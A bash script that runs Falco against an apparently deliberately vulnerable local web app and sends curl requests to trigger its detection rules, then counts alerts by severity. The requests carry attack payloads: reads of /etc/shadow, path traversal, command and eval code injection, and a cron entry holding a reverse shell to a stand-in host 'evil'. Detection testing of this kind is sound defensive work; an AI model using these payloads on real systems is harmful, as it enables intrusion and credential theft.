#!/usr/bin/env bash
set -euo pipefail

ALERTS_FILE=/tmp/falco-alerts.json
RESULTS_FILE=falco-results.json
APP_PID=""

cleanup() {
    echo "Cleaning up..."
    [ -n "$APP_PID" ] && kill "$APP_PID" 2>/dev/null || true
    sleep 1
}

trap cleanup EXIT

echo "=== Starting Falco ==="
falco \
    -o json_output=true \
    -o stdout_output.enabled=false \
    -o file_output.enabled=true \
    -o file_output.filename="$ALERTS_FILE" \
    -o file_output.keep_alive=true \
    -r falco-rules/vuln-app-rules.yaml \
    -r /etc/falco/falco_rules.yaml \
    -M 30 \
    &
FALCO_PID=$!
sleep 3

echo "=== Starting application ==="
cd app
gunicorn -b 0.0.0.0:5000 app:app &
APP_PID=$!
sleep 2

echo "=== Triggering security issues ==="

echo "--- [CRITICAL] Reading sensitive file ---"
curl -s -o /dev/null "http://localhost:5000/readfile?path=/etc/shadow"

echo "--- [CRITICAL] Writing to cron ---"
curl -s -o /dev/null -X POST http://localhost:5000/write-cron \
    -H "Content-Type: application/json" \
    -d '{"entry":"* * * * * root bash -i >& /dev/tcp/evil/53 0>&1"}'

echo "--- [HIGH] Command injection ---"
curl -s -o /dev/null -X POST http://localhost:5000/run \
    -H "Content-Type: application/json" \
    -d '{"cmd":"cat /etc/shadow"}'

echo "--- [HIGH] Path traversal ---"
curl -s -o /dev/null "http://localhost:5000/readfile?path=../../etc/shadow"

echo "--- [HIGH] Code injection via eval ---"
curl -s -o /dev/null -X POST http://localhost:5000/exec \
    -H "Content-Type: application/json" \
    -d '{"code":"__import__(\"os\").system(\"id\")"}'

echo "--- [MEDIUM] Weak crypto ---"
curl -s -o /dev/null "http://localhost:5000/crypto"

echo "--- [INFO] Normal request ---"
curl -s -o /dev/null "http://localhost:5000/"

sleep 5

echo "=== Stopping Falco ==="
kill "$FALCO_PID" 2>/dev/null || true
wait "$FALCO_PID" 2>/dev/null || true

cp "$ALERTS_FILE" "$RESULTS_FILE" 2>/dev/null || echo "[]" > "$RESULTS_FILE"

echo "=== Scan complete. Results: $RESULTS_FILE ==="
wc -l "$RESULTS_FILE" 2>/dev/null || echo "No alerts captured"
echo "Total alerts: $(jq length "$RESULTS_FILE" 2>/dev/null || echo 0)"

# Categorize by severity
for level in CRITICAL HIGH WARNING NOTICE INFO DEBUG; do
    count=$(jq "[.[] | select(.priority==\"$level\")] | length" "$RESULTS_FILE" 2>/dev/null || echo 0)
    echo "  $level: $count"
done
